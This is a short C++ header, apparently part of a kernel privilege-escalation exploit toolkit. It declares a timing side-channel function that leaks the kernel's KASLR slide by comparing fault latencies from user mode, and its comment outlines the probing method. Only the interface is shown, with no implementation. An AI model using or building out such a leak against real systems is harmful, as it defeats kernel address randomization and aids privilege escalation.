#ifndef LSPRIVILEGE_ROUTE_SIGRETURN_KASLR_TIMING_H
#define LSPRIVILEGE_ROUTE_SIGRETURN_KASLR_TIMING_H

#include <cstdint>
#include <optional>

namespace lsprivilege::route::sigreturn {
    /* EL0 fault-latency KASLR leak: probe one page per KASLR-aligned slot and
     * classify mapped kernel image slots (permission fault) versus unmapped
     * slots (translation fault).  The caller supplies the image's mapped/init
     * hole/mapped slot template for its ABI. */
    struct TimingSlideConfig final {
        std::uintptr_t image_text_base = 0;
        std::uint64_t kaslr_align = 0;
        std::uint32_t mapped_prefix_slots = 0;
        std::uint32_t unmapped_hole_slots = 0;
        std::uint32_t mapped_suffix_slots = 0;
    };

    [[nodiscard]] std::optional<std::uintptr_t> leak_kaslr_slide_timing(
        const TimingSlideConfig &config) noexcept;
} // namespace lsprivilege::route::sigreturn

#endif
